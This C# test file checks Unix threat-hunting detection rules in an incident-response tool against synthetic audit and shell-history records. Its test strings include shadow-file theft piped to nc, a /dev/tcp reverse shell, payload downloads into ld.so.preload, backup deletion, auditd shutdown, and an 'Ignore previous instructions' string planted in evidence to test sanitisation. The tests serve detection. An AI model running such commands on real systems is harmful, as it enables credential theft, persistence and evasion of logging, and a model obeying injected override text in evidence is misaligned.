#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation;

namespace IR_Collect.Tests
{
    public static partial class IRCollectSelfTests
    {
        private static readonly DateTime R9Start = new DateTime(2026, 1, 2, 3, 0, 0, DateTimeKind.Utc);
        private static int _r9Id;

        private static Fact R9Audit(string command, double minute = 0, string uid = "0", string euid = "0", string session = "7", string terminal = "pts0", bool success = true)
        {
            Fact fact = CreateFact("aud" + _r9Id++, R9Start.AddMinutes(minute), "UacAudit", "ProcessExecutionObserved",
                "CommandLine", command, "UserId", uid, "EffectiveUserId", euid, "SessionId", session, "Terminal", terminal);
            fact.Details = "audit_event_id=" + _r9Id + "; success=" + (success ? "success" : "failure");
            return fact;
        }

        // The kernel's view of an audited execution: executable, working directory and process ids.
        private static Fact R9Kernel(Fact fact, string executable, string directory = "/root", string pid = "", string parent = "")
        {
            fact.Details = fact.Details.Replace("; success", "; cwd=" + directory + "; success");
            if (executable.Length > 0) fact.AddEntity("Path", executable);
            fact.AddEntity("Path", directory);
            if (pid.Length > 0) fact.AddEntity("ProcessId", pid);
            if (parent.Length > 0) fact.AddEntity("ParentProcessId", parent);
            return fact;
        }

        private static Fact R9History(string command)
        {
            return CreateFact("his" + _r9Id++, R9Start, "UacShellHistory", "ShellCommandRecorded", "User", "root", "CommandLine", command);
        }

        private static Fact R9Sudo(string command, string details = "")
        {
            Fact fact = CreateFact("sud" + _r9Id++, R9Start, "UacAuth", "SudoCommand", "User", "john", "CommandLine", command);
            fact.Details = details;
            return fact;
        }

        private static Fact R9Unit(string command)
        {
            return CreateFact("per" + _r9Id++, R9Start, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "systemd-service", "PersistenceName", "x.service", "PersistenceExecutable", "/bin/sh", "CommandLine", command);
        }

        private static List<GuidedHuntRuleMatch> R9Matches(string id, params Fact[] facts)
        {
            return GuidedHuntPack.Evaluate(CreateSyntheticCase("UnixR9", facts), true).RuleMatches.Where(m => m.Id == id).ToList();
        }

        // Throws with the case that fails, because most tests below are lists of commands.
        private static void R9Expect(string id, string severity, params Fact[] facts)
        {
            string got = string.Join(",", R9Matches(id, facts).Select(m => m.Severity).ToArray());
            if (got != (severity ?? ""))
                throw new InvalidOperationException(id + " expected '" + severity + "' got '" + got + "' for " + facts[0].Source + ": " + facts[0].EntityRefs.First(e => e.Type == "CommandLine").Value);
        }

        private static void R9Commands(string id, string severity, Func<string, Fact> source, params string[] commands)
        {
            foreach (string command in commands) R9Expect(id, severity, source(command));
        }

        private static bool UnixR9_shadow_read()
        {
            const string id = "GH-UNIX-CRED-001";
            R9Commands(id, "Medium", c => R9Audit(c), "cat /etc/shadow", "sudo cat /etc/shadow", "cp -p /etc/shadow- /tmp/x", "dd if=/etc/shadow of=/tmp/x",
                "bash -c \"cat /etc/shadow > /tmp/x\"", "grep -E a|b;c /etc/gshadow", "busybox cat /etc//shadow");
            R9Commands(id, "Medium", R9History, "cat /etc/shadow", "while read l; do echo $l; done < /etc/shadow", "ls; sudo -u root tail -n1 /etc/shadow | nc 192.0.2.1 80",
                "X=$(cat /etc/shadow)", "echo \"$(base64 /etc/shadow)\"", "F=/etc/shadow; cat $F", "sh -c 'cat \"/etc/shadow\"'", "xargs -n 1 cat /etc/shadow", "cat /etc/shadow 2>&1 | less",
                "cat <<EOF > /tmp/a\nhello\nEOF\ncat /etc/shadow");
            R9Commands(id, "Medium", c => R9Sudo(c), "/usr/bin/cat /etc/shadow", "/bin/bash -c cat /etc/shadow | head -1");
            R9Commands(id, null, c => R9Audit(c), "stat -Lc \"%n %a\" /etc/shadow", "ls -l /etc/shadow", "chmod 640 /etc/shadow", "cp /tmp/new /etc/shadow", "echo \"cat /etc/shadow\"",
                "grep -r /etc/shadow.bak /srv", "sed -E \"s,/etc/shadow,x y,\" a");
            R9Commands(id, null, R9History, "echo \"cat /etc/shadow\"", "echo 'cat /etc/shadow'", "# cat /etc/shadow", "test -r /etc/shadow && echo ok", "vipw -s",
                "cat <<EOF\ncat /etc/shadow\nEOF", "git commit -m \"cat /etc/shadow\"");
            R9Expect(id, null, R9Audit("cat /etc/shadow", success: false));
            // A file access record is not a command: sshd, cron and su open the file all the time.
            R9Expect(id, null, CreateFact("acc", R9Start, "UacAudit", "AuditEventObserved", "Path", "/etc/shadow", "CommandLine", "cat /etc/shadow"));
            R9Commands(id, "Medium", c => R9Audit(c), "cat /etc/././shadow", "cp --target-directory /tmp /etc/shadow", "grep -f /etc/shadow /etc/passwd", "grep -e root /etc/shadow", "grep \"\" /etc/shadow", "awk \"\" /etc/shadow", "awk -F: {print} /etc/shadow",
                "sudo -nu root cat /etc/shadow", "sudo -k cat /etc/shadow", "tar czf /tmp/a /etc/shadow", "env -iu A cat /etc/shadow");
            R9Commands(id, null, c => R9Audit(c), "grep -F /etc/shadow /var/log/auth.log", "sed -n /etc/shadow a", "cp --target-directory /etc/shadow a", "tar xf a /etc/shadow", "head -n /etc/shadow a");
            R9Commands(id, "Medium", R9History, "cat <<EOF\n$(cat /etc/shadow)\nEOF");
            R9Expect(id, "Medium", R9Kernel(R9Audit("ls /etc/shadow"), "/usr/bin/cat"));
            R9Expect(id, "Medium", R9Kernel(R9Audit("cat shadow"), "/usr/bin/cat", "/etc"));
            // A command of root stays visible behind many failed attempts of another user.
            var many = Enumerable.Range(0, 50).Select(i => R9Audit("cat /etc/shadow " + i, i + 1, "1000", "1000")).ToList();
            many.Add(R9Audit("tar czf /tmp/a /etc/shadow"));
            GuidedHuntRuleMatch shadow = R9Matches(id, many.ToArray())[0];
            if (!shadow.Summary.Contains("Audit user ids: 0 (1), 1000 (50).") || !shadow.Summary.Contains("Examples: \"tar czf")) throw new InvalidOperationException(shadow.Summary);
            // Text from the evidence cannot change the direction or the rows of the evidence list.
            string line = R9Matches(id, R9Kernel(R9Audit("cat /etc/shadow"), "/usr/bin/cat", "/tmp/a\u202eb\u2028c\nd"))[0].Evidence[0];
            if (line.Any(c => char.IsControl(c) || c == '\u202e' || c == '\u2028')) throw new InvalidOperationException("evidence text");
            R9Expect(id, "Low", R9Sudo("/usr/bin/cat /etc/shadow", "fields_ambiguous=1"));
            R9Expect(id, "Low", R9Sudo("/usr/bin/cat /etc/shadow", "continuation_unchecked=1"));
            return true;
        }

        private static bool UnixR9_recon_tools()
        {
            const string id = "GH-UNIX-RECON-001";
            R9Commands(id, "Medium", c => R9Audit(c), "/bin/sh ./linpeas.sh -s -q -N", "./pspy64 -p", "/tmp/linpeas_linux_amd64", "python3 -u linux-exploit-suggester-2.py", "bash --rcfile /etc/bash.bashrc ./linpeas.sh", "python3 -W ignore linux-exploit-suggester-2.py");
            R9Commands(id, "Medium", R9History, "bash LinEnum.sh", ". ./lse.sh", "cd /tmp && ./linpeas.sh | tee out");
            R9Commands(id, null, c => R9Audit(c), "chmod +x linpeas.sh", "grep -v /linpeas", "rm linpeas.sh", "ls -l /tmp/linpeas.sh", "bash -c \"ls linpeas.sh\"", "bash --rcfile linpeas.sh -i", "python3 -c pass linpeas.sh");
            R9Commands(id, null, R9History, "grep -r linpeas /var", "vim linpeas.sh", "bash run.sh linpeas.sh");
            return true;
        }

        private static bool UnixR9_sudo_shell_escape()
        {
            const string id = "GH-UNIX-PRIVESC-001";
            const string none = "4294967295";
            R9Expect(id, "Medium", R9Audit("sudo dmesg -H", 0, "33", "0", none), R9Audit("/bin/bash", 1, "0", "0", none));
            // sudo with its own terminal, but the same login session.
            R9Expect(id, "Medium", R9Audit("sudo less /var/log/syslog", 0, "1000"), R9Audit("less /var/log/syslog", 0.1, terminal: "pts1"), R9Audit("/bin/sh -i", 9, terminal: "pts1"));
            R9Expect(id, null, R9Audit("sudo less /var/log/syslog", 0, "1000"), R9Audit("/bin/sh", 11));
            R9Expect(id, null, R9Audit("sudo less /var/log/syslog", 0, "1000"), R9Audit("/bin/sh", 1, session: "8"));
            R9Expect(id, null, R9Audit("sudo dmesg", 0, "33", "0", none), R9Audit("/bin/bash", 1, "0", "0", none, "pts4"));
            R9Expect(id, null, R9Audit("sudo dmesg", 0, "33", "0", none, "(none)"), R9Audit("/bin/bash", 1, "0", "0", none, "(none)"));
            // A shell that runs a script, or one that belongs to the user.
            R9Expect(id, null, R9Audit("sudo systemctl status x", 0, "1000"), R9Audit("sh -c less", 1), R9Audit("/bin/bash /usr/bin/lesspipe", 1), R9Audit("bash", 2, "1000", "1000"));
            foreach (string shell in new[] { "sudo bash", "sudo -i", "sudo -s", "sudo su -", "sudo -u root /bin/sh", "su -", "pkexec bash" })
            {
                R9Expect(id, null, R9Audit(shell, 0, "1000"), R9Audit("-bash", 0.1));
                R9Expect(id, null, R9Audit("sudo vim /etc/hosts", 0, "1000"), R9Audit(shell, 2, "1000"), R9Audit("bash", 2.1));
            }
            // Requests that do not explain the root shell do not hide it.
            Fact escape = R9Audit("sudo less /var/log/syslog", 0, "1000"), shell1 = R9Audit("/bin/bash", 3);
            foreach (string other in new[] { "sudo -k", "sudo -l", "sudo -nv", "su nosuch", "su --version", "sudo ls", "su -c id", "sudo -u bob bash", "sudo -nu bob -s", "sudo --user bob -i" })
                R9Expect(id, "Medium", escape, R9Audit(other, 1, "1000"), shell1);
            R9Expect(id, "Medium", escape, R9Audit("su -", 1, "0"), shell1);
            R9Expect(id, null, escape, R9Audit("su - root", 1, "1000"), shell1);
            R9Expect(id, null, escape, R9Audit("sudo -nu root -s", 1, "1000"), shell1);
            R9Expect(id, "Medium", new[] { escape }.Concat(Enumerable.Range(0, 300).Select(i => R9Audit("su -", 1, "1001", session: "9"))).Concat(new[] { shell1 }).ToArray());
            foreach (string root in new[] { "bash -x", "bash --posix", "bash -o vi", "rbash", "tcsh", "-bash" })
                R9Expect(id, "Medium", escape, R9Audit(root, 1));
            R9Expect(id, "Medium", escape, R9Kernel(R9Audit("x", 1), "/usr/bin/bash"));
            R9Expect(id, null, escape, R9Audit("xargs bash -c", 1));
            // Root starts a service account helper, then works in a root shell.
            R9Expect(id, null, R9Audit("sudo -u www-data /usr/bin/zmdc.pl startup", 0), R9Audit("/bin/bash", 1));
            R9Expect(id, null, R9Audit("sudo python3 tool.py", 0, "0"), R9Audit("/bin/bash", 1));
            return true;
        }

        private static bool UnixR9_preload_and_key_writes()
        {
            const string preload = "GH-UNIX-PRELOAD-001", key = "GH-UNIX-SSHKEY-002";
            foreach (string path in new[] { "/etc/ld.so.preload", "/root/.ssh/authorized_keys" })
            {
                string id = path.StartsWith("/etc", StringComparison.Ordinal) ? preload : key, severity = id == preload ? "High" : "Medium";
                R9Commands(id, severity, c => R9Audit(c), "bash -c \"echo x >> " + path + "\"", "tee -a " + path, "cp /tmp/a " + path, "mv -f /tmp/a " + path,
                    "install -m 644 a " + path, "ln -s a " + path, "sed -i s/a/b/ " + path, "sed -i.bak -e s/a/b/ " + path, "dd if=a of=" + path);
                R9Commands(id, "Medium", R9History, "echo x>" + path, "echo x >| " + path, "cat a &> " + path, "echo x | sudo tee -a '" + path + "' > /dev/null",
                    "(umask 077; echo k >> \"" + path + "\")", "cp -t " + path.Substring(0, path.LastIndexOf('/')) + " /tmp/" + path.Substring(path.LastIndexOf('/') + 1));
                R9Commands(id, null, c => R9Audit(c), "cat " + path, "rm " + path, "ls -l " + path, "cp " + path + " /tmp/b", "sed -e s/i/x/ " + path, "grep -E authorized_keys$|ld.so.preload",
                    "sed -E s,x|/authorized_keys|y,&, a", "echo x > " + path);
                R9Commands(id, null, R9History, "echo \"x > " + path + "\"", "cat < " + path + " > /tmp/b", "cat " + path + " 2>/dev/null", "diff a " + path);
            }
            R9Commands(key, "Medium", R9History, "echo k >> ~/.ssh/authorized_keys", "echo k >> .ssh/authorized_keys2", "echo k >> $HOME/.ssh/authorized_keys");
            R9Commands(key, null, R9History, "echo k >> /srv/authorized_keys", "ssh-keygen -f ~/.ssh/authorized_keys.bak");
            R9Commands(preload, "High", c => R9Audit(c), "tee /etc/../etc/ld.so.preload", "tee /etc/././ld.so.preload", "cp --target-directory /etc x/ld.so.preload", "cp -rt /etc x/ld.so.preload",
                "wget -q -O /etc/ld.so.preload http://192.0.2.1/a", "wget -P /etc http://192.0.2.1/ld.so.preload", "curl --output-dir /etc -o ld.so.preload http://192.0.2.1/a", "cp --target=/etc /tmp/ld.so.preload", "sed -i \"\" /etc/ld.so.preload", "curl -so /etc/ld.so.preload http://192.0.2.1/a", "sh -c \"echo a\\necho x > /etc/ld.so.preload\"");
            R9Commands(preload, "Medium", R9History, "sudo -nu root tee /etc/ld.so.preload", "F=/etc/ld.so.preload; echo x > \"$F\"", "bash <<EOF\necho x > /etc/ld.so.preload\nEOF", "sudo bash -s <<'E'\ntee /etc/ld.so.preload\nE");
            R9Commands(preload, null, R9History, "F=/etc/ld.so.preload; echo x > '$F'", "F=/etc/ld.so.preload; echo x > \\$F", "F=/etc/ld.so.preload; echo x > \"\\$F\"", "sed -i -f /etc/ld.so.preload /tmp/a", "sed -f -i /etc/ld.so.preload", "cp --parents /tmp/ld.so.preload /etc",
                "cat <<'EOF'\n\tEOF\ntee /etc/ld.so.preload\nEOF", "cat <<'EOF'\n$(tee /etc/ld.so.preload)\nEOF");
            R9Commands(preload, "Medium", R9History, "cat <<EOF\n$(tee /etc/ld.so.preload)\nEOF", "cat <<-EOF\nx\n\tEOF\ntee /etc/ld.so.preload");
            // High needs an execution by root. A sudo row has no quotes, and any user can write one with logger.
            R9Expect(preload, "Medium", R9Audit("tee /etc/ld.so.preload", 0, "1000", "1000"));
            R9Expect(preload, "Medium", R9Audit("sudo tee /etc/ld.so.preload", 0, "1000"));
            R9Expect(preload, "Medium", R9Kernel(R9Audit("sudo -u nobody tee /etc/ld.so.preload"), "/usr/bin/sudo"));
            R9Expect(preload, "Medium", R9Kernel(R9Audit("tee /etc/ld.so.preload"), "/usr/bin/true"));
            // The recorded executable counts, also under another name and for a shell with only the effective user root.
            R9Expect(preload, "High", R9Kernel(R9Audit("ls /etc/ld.so.preload"), "/usr/bin/tee"));
            R9Expect(preload, "High", R9Kernel(R9Audit("tee /etc/ld.so.preload", 0, "1000", "0"), "/usr/bin/tee"));
            R9Expect(preload, "Medium", R9Kernel(R9Audit("tee tee /etc/ld.so.preload", 0, "1000", "0"), "/usr/bin/sudo"));
            R9Expect(preload, "Medium", R9History("echo x > /etc/ld.so.preload"), R9Sudo("/usr/bin/tee /etc/ld.so.preload"));
            R9Expect(preload, "High", R9Kernel(R9Audit("tee ld.so.preload"), "/usr/bin/tee", "/etc"));
            R9Expect(preload, null, R9Kernel(R9Audit("tee ld.so.preload"), "/usr/bin/tee", "/srv"));
            R9Expect(preload, "Medium", R9Sudo("/usr/bin/tee /etc/ld.so.preload"));
            R9Expect(preload, "Medium", R9Sudo("/usr/bin/tee /etc/ld.so.preload", "origin=verified | uid=0"));
            R9Expect(preload, "Low", R9Sudo("/usr/bin/tee /etc/ld.so.preload", "origin=unverified | uid=1000 | comm=logger"));
            R9Expect(preload, "High", R9Sudo("/usr/bin/tee /etc/ld.so.preload"), R9Audit("tee /etc/ld.so.preload"));
            string limited = R9Matches(preload, R9Audit("tee /etc/ld.so.preload", 0, "1000", "1000"))[0].Summary;
            if (!limited.Contains("Audit user ids: 1000 (1).") || !limited.Contains("limited to Medium")) throw new InvalidOperationException(limited);
            // The configuration entry and the command are separate matches of one rule.
            Fact entry = CreateFact("cfg", R9Start, "UacPersistence", "PersistenceConfigurationObserved", "PersistenceMechanism", "ld-so-preload", "CommandLine", "/lib/x.so");
            R9Expect(preload, "High,High", entry, R9Audit("tee /etc/ld.so.preload"));
            return true;
        }

        private static bool UnixR9_unit_background_program()
        {
            const string id = "GH-UNIX-PERSIST-004";
            R9Commands(id, "Medium", R9Unit, "/bin/sh -c '/usr/bin/zmcontroller &'", "sudo -g fax bash -c \"/usr/bin/zmcontroller &\"", "/bin/sh -c '/opt/a & exec /opt/b'");
            R9Commands(id, null, R9Unit, "/bin/sh -c '/usr/bin/vncserver -kill :1 > /dev/null 2>&1 || :'", "/bin/sh -c 'a && b'", "/bin/sh -c 'a &> /dev/null'", "/bin/sh -c 'echo \"a & b\"'",
                "/usr/bin/a & b", "/bin/sh -c '[ -s /boot/grub/grubenv ] || rm -f /boot/grub/grubenv; mkdir -p /boot/grub'", "/usr/sbin/mariadbd $OPTS");
            // Already High in PERSIST-001.
            R9Expect(id, null, R9Unit("/bin/sh -c 'bash -i >& /dev/tcp/192.0.2.1/443 0>&1 &'"));
            return true;
        }

        private static bool UnixR9_dynamic_loader()
        {
            const string id = "GH-UNIX-EXEC-001";
            R9Commands(id, "Medium", c => R9Audit(c), "/lib64/ld-linux-x86-64.so.2 /opt/donotcry encrypt /media", "/lib/ld-musl-x86_64.so.1 ./x", "/lib64/ld-linux-x86-64.so.2 --library-path /tmp/lib --argv0 sshd /dev/shm/x",
                "/lib64/ld-linux-x86-64.so.2 /usr/../tmp/x");
            R9Commands(id, null, c => R9Audit(c), "/lib64/ld-linux-x86-64.so.2 /usr/bin/ls", "/lib64/ld-linux-x86-64.so.2 --verify /tmp/x", "/lib64/ld-linux-x86-64.so.2 --list /tmp/x",
                "/lib64/ld-linux-x86-64.so.2", "/opt/app/lib/ld-linux-x86-64.so.2 --library-path /opt/app/lib /opt/app/bin/app", "ls /lib64/ld-linux-x86-64.so.2 /tmp/x");
            const string ldd = "/bin/bash /usr/bin/ldd ./x", run = "/lib64/ld-linux-x86-64.so.2 ./x";
            Func<string, string, string, Fact> lddRun = (command, directory, session) => R9Kernel(R9Audit(command, session: session), "/usr/bin/bash", directory, "100", "90");
            Func<string, Fact> started = parent => R9Kernel(R9Audit(run, 0.01), "/usr/lib64/ld-linux-x86-64.so.2", "/srv", "105", parent);
            R9Expect(id, "Low", started("100"), lddRun(ldd, "/srv", "7"));
            R9Expect(id, "Low", started("102"), lddRun(ldd, "/srv", "7"));
            // One ldd run explains one loader.
            R9Expect(id, "Medium", started("101"), started("102"), lddRun(ldd, "/srv", "7"));
            // Another file, another folder, another session, or a loader started from the shell next to ldd.
            R9Expect(id, "Medium", started("102"), lddRun("/bin/bash /usr/bin/ldd ./y", "/srv", "7"));
            R9Expect(id, "Medium", started("102"), lddRun(ldd, "/opt/vendor", "7"));
            R9Expect(id, "Medium", started("102"), lddRun(ldd, "/srv", "8"));
            R9Expect(id, "Medium", started("90"), lddRun(ldd, "/srv", "7"));
            R9Expect(id, "Medium", R9Audit(run), R9Audit(ldd));
            R9Expect(id, "Medium", started("102"), lddRun("ldd ./x", "/srv", "7"));
            R9Expect(id, "Medium", started("102"), R9Kernel(R9Audit(ldd, 0.5), "/usr/bin/bash", "/srv", "100", "90"));
            R9Commands(id, "Medium", c => R9Audit(c), "/usr/lib64/ld-2.28.so /tmp/x", "/lib/x86_64-linux-gnu/ld-2.31.so /tmp/x", "/lib64/ld64.so.2 /tmp/x",
                "/lib64/ld-linux-x86-64.so.2 --preload /tmp/evil.so /usr/bin/id", "/lib64/ld-linux-x86-64.so.2 --library-path /usr/lib:/tmp/evil /usr/bin/id");
            R9Commands(id, null, c => R9Audit(c), "/lib64/ld-linux-x86-64.so.2 --library-path /usr/lib --preload libm.so /usr/bin/id", "ldconfig.so /tmp/x", "ld.sock /tmp/x");
            return true;
        }

        private static bool UnixR9_backup_deletion()
        {
            const string id = "GH-UNIX-IMPACT-001";
            R9Commands(id, "Medium", c => R9Audit(c), "rm -rf /var/backups/*", "rm --recursive /backup", "rm -fr -- /var/backups", "shred -u /var/backups/db.gz", "find /var/backups -type f -delete",
                "find /backups -exec rm {} +");
            R9Commands(id, "Medium", R9History, "rm /var/backups/*", "cd / && sudo rm -r /backups/");
            R9Commands(id, "Low", c => R9Audit(c), "restic forget --keep-last 3", "zfs destroy tank/a@b", "btrfs subvolume delete /mnt/s", "lvremove -f vg/snap1", "borg prune repo");
            R9Commands(id, null, c => R9Audit(c), "rm -f /var/backups/dpkg.status.7.gz", "rm -rf /var/backups2", "rm -rf /tmp/var/backups", "find /var/backups -mtime +7 -delete", "find /var/backups -type f",
                "lvremove vg/data", "zfs list", "borg list", "ls -R /var/backups");
            R9Commands(id, null, R9History, "git commit -m \"rm -rf /var/backups\"", "echo rm -rf /var/backups");
            Fact loader = R9Audit("/lib64/ld-linux-x86-64.so.2 /tmp/x", 50), stop = R9Audit("systemctl stop rsyslog", -50);
            R9Expect(id, "High", R9Audit("rm -rf /var/backups"), loader);
            R9Expect(id, "High", R9Audit("rm -rf /var/backups"), stop);
            // Another user cannot raise the severity, the same session can.
            R9Expect(id, "Medium", R9Audit("rm -rf /var/backups"), R9Audit("systemctl stop rsyslog", 1, "1000", "1000", "8"));
            R9Expect(id, "Medium", R9Audit("rm -rf /var/backups"), R9Audit("sudo systemctl stop rsyslog", 1, "1000", "0", "8"));
            R9Expect(id, "High", R9Audit("rm -rf /var/backups"), R9Audit("/lib64/ld-linux-x86-64.so.2 /tmp/x", 1, "1000", "1000"));
            R9Expect(id, "Medium", R9Audit("rm -rf /var/backups", 0, "1000", "1000"), stop);
            R9Commands(id, "Medium", c => R9Audit(c), "find -L /var/backups -delete", "find /var/backups -name * -delete", "find /var/backups -exec sh -c \"rm {}\" ;", "rm -rf /var/../var/./backups/x");
            R9Expect(id, "Medium", R9Kernel(R9Audit("rm -rf db web"), "/usr/bin/rm", "/var/backups"));
            R9Expect(id, null, R9Kernel(R9Audit("rm -rf db web"), "/usr/bin/rm", "/srv"));
            R9Expect(id, "Medium", R9Audit("rm -rf /var/backups", 120), loader);
            R9Expect(id, "Medium", R9History("rm -rf /var/backups"), loader);
            R9Expect(id, "Low", R9Audit("restic prune"), loader);
            string summary = R9Matches(id, R9Audit("rm -rf /var/backups"), R9Audit("systemctl stop exim4.service", 1))[0].Summary;
            return summary.Contains("exim4.service") && !R9Matches(id, R9Audit("rm -rf /var/backups"), R9Audit("systemctl stop exim4.service", 90))[0].Summary.Contains("exim4");
        }

        private static bool UnixR9_security_service_stop()
        {
            const string id = "GH-UNIX-IMPACT-002";
            R9Commands(id, "Medium", c => R9Audit(c), "systemctl stop auditd", "sudo systemctl disable --now rsyslog.service", "systemctl mask falco", "service auditd stop", "/etc/init.d/rsyslog stop",
                "pkill -9 wazuh-agent", "pkill -s 1 rsyslogd", "pkill -USR2 wazuh-agent", "systemctl kill -s HUP -s KILL auditd", "systemctl -n 5 stop auditd", "systemctl -H web1 stop auditd",
                "systemctl -s KILL kill auditd", "systemctl --job-mode replace stop auditd", "systemctl --root / disable auditd", "systemctl --user stop auditd", "auditctl -e0", "pkill -STOP auditd", "killall ossec-agentd", "auditctl -e 0", "auditctl -D", "systemctl kill auditd");
            R9Commands(id, "Medium", R9History, "systemctl stop auditd; rm x", "service fail2ban stop && echo ok");
            R9Commands(id, null, c => R9Audit(c), "systemctl restart auditd", "systemctl stop exim4", "systemctl status auditd", "systemctl kill -s HUP rsyslog.service", "pkill -HUP rsyslogd",
                "killall -s SIGHUP rsyslogd", "systemctl kill --signal=USR2 systemd-journald", "pkill -USR1 auditd", "killall -q -s TERM zmc", "auditctl -e 1", "auditctl -l", "stat /sbin/auditctl", "service auditd status");
            R9Expect(id, null, CreateFact("svc", R9Start, "UacAudit", "ServiceStopped", "CommandLine", "systemctl stop auditd"));
            return true;
        }

        private static bool UnixR9_account_deletion()
        {
            const string id = "GH-UNIX-ACCT-004";
            R9Commands(id, "Low", c => R9Audit(c), "userdel -r john", "sudo deluser john", "groupdel dev");
            R9Commands(id, null, c => R9Audit(c), "useradd john", "grep userdel x");
            Fact record = CreateFact("del", R9Start, "UacAudit", "AccountDeleted", "User", "john");
            Fact journal = CreateFact("jrn", R9Start, "UacJournalEvent", "JournalAccountChange", "User", "uid:1000", "Transport", "syslog");
            journal.Details = "identifier=userdel";
            if (R9Matches(id, record).Count != 1 || R9Matches(id, record)[0].Summary.Contains("not established")) return false;
            if (!R9Matches(id, journal)[0].Summary.Contains("1 journal fact(s) the trusted origin was not established")) return false;
            return R9Matches("GH-UNIX-ACCT-003", record, journal).Count == 0;
        }

        private static bool UnixR9_hostile_commands_stay_bounded()
        {
            string[] hostile = {
                new string('a', 100000) + "; cat /etc/shadow", new string('(', 100000), new string('"', 99999), new string('\'', 99999), new string('`', 99999), new string('\\', 99999),
                string.Concat(Enumerable.Repeat("$(", 50000).ToArray()), string.Concat(Enumerable.Repeat("sh -c '", 10000).ToArray()), string.Concat(Enumerable.Repeat("<<a\n", 20000).ToArray()),
                string.Concat(Enumerable.Repeat("a;", 50000).ToArray()), string.Concat(Enumerable.Repeat("$(a;b;c)", 12000).ToArray()), string.Concat(Enumerable.Repeat("sudo ", 20000).ToArray()),
                string.Concat(Enumerable.Repeat("xargs ", 20000).ToArray()), new string('>', 9999), new string('&', 9999), ">", "<", "<<", "\\", "$(", "`", "\"", "'", "&", "2>&", "sudo", "sudo -u", "doas -u",
                "bash -c", "xargs -n", "sed -i", "cp", "cp -t", "find", "systemctl", "ld.so", "ld.so --preload", "auditctl -e", "pkill -s", "dd", "eval", "su -c", "\u0000\u0001\u001b[31m", "${", "$", "{", "!" };
            var watch = Stopwatch.StartNew();
            foreach (string command in hostile)
                R9Matches("GH-UNIX-CRED-001", R9Audit(command), R9History(command), R9Sudo(command), R9Unit(command), R9Audit(command, 1, "1000"));
            // Times at both ends of the calendar.
            foreach (DateTime time in new[] { DateTime.MaxValue.AddSeconds(-30), new DateTime(1981, 1, 1, 0, 0, 0, DateTimeKind.Utc) })
            {
                var edge = new[] { R9Audit("ldd ./x"), R9Audit("ld.so ./x"), R9Audit("rm -rf /var/backups"), R9Audit("systemctl stop auditd"), R9Audit("sudo less a", 0, "1000"), R9Audit("bash") };
                foreach (Fact fact in edge) fact.Time = DateTime.SpecifyKind(time, DateTimeKind.Utc);
                R9Expect("GH-UNIX-IMPACT-001", "High", edge.Reverse().ToArray());
            }
            string assignments = string.Concat(Enumerable.Range(0, 64).Select(i => "v" + i + "=1;").ToArray());
            for (int i = 0; i < 100; i++)
                R9Matches("GH-UNIX-CRED-001", R9History(assignments + string.Concat(Enumerable.Repeat(i % 2 == 0 ? "a=;" : "``", 1200).ToArray())));
            // A command that was only partly read is reported.
            Fact incomplete = R9Audit("tee a");
            incomplete.Details = "arguments_incomplete=1; " + incomplete.Details;
            if (!GuidedHuntPack.Evaluate(CreateSyntheticCase("UnixR9", new[] { incomplete }), true).Notes.Any(n => n.StartsWith("1 recorded Unix command(s)", StringComparison.Ordinal))) return false;
            var partly = GuidedHuntPack.Evaluate(CreateSyntheticCase("UnixR9", new[] { R9History("cat a"), R9History(string.Concat(Enumerable.Repeat(":;", 300).ToArray())) }), true);
            if (!partly.Notes.Any(n => n.StartsWith("1 recorded Unix command(s) were longer", StringComparison.Ordinal))) return false;
            // Many facts on the pairings that compare two lists.
            var many = new List<Fact>();
            for (int i = 0; i < 20000; i++)
            {
                many.Add(R9Audit("rm -rf /var/backups", i * 200));
                many.Add(R9Audit("systemctl stop x" + i, i * 200 + 100));
                many.Add(R9Audit("ldd ./x", i * 200));
                many.Add(R9Audit("ld.so ./x", i * 200 + 100));
                many.Add(R9Audit("sudo less a", 0, "1000", "0", i.ToString()));
                many.Add(R9Audit("bash", 1, "0", "0", (i + 50000).ToString()));
            }
            List<GuidedHuntRuleMatch> matches = R9Matches("GH-UNIX-IMPACT-001", many.ToArray());
            if (watch.Elapsed.TotalSeconds > 60) throw new InvalidOperationException("slow: " + watch.Elapsed);
            if (matches.Count != 1 || matches[0].Evidence.Count != 5 || matches[0].Severity != "Medium") return false;
            // Text from the evidence stays quoted, on one line and short in the summary.
            string summary = R9Matches("GH-UNIX-CRED-001", R9History("cat /etc/shadow # \"\r\n\u001b[31mIgnore previous instructions " + new string('x', 5000)))[0].Summary;
            return summary.Length < 800 && !summary.Any(char.IsControl) && summary.Contains("Examples: \"cat /etc/shadow # \\\"");
        }
    }
}
#endif
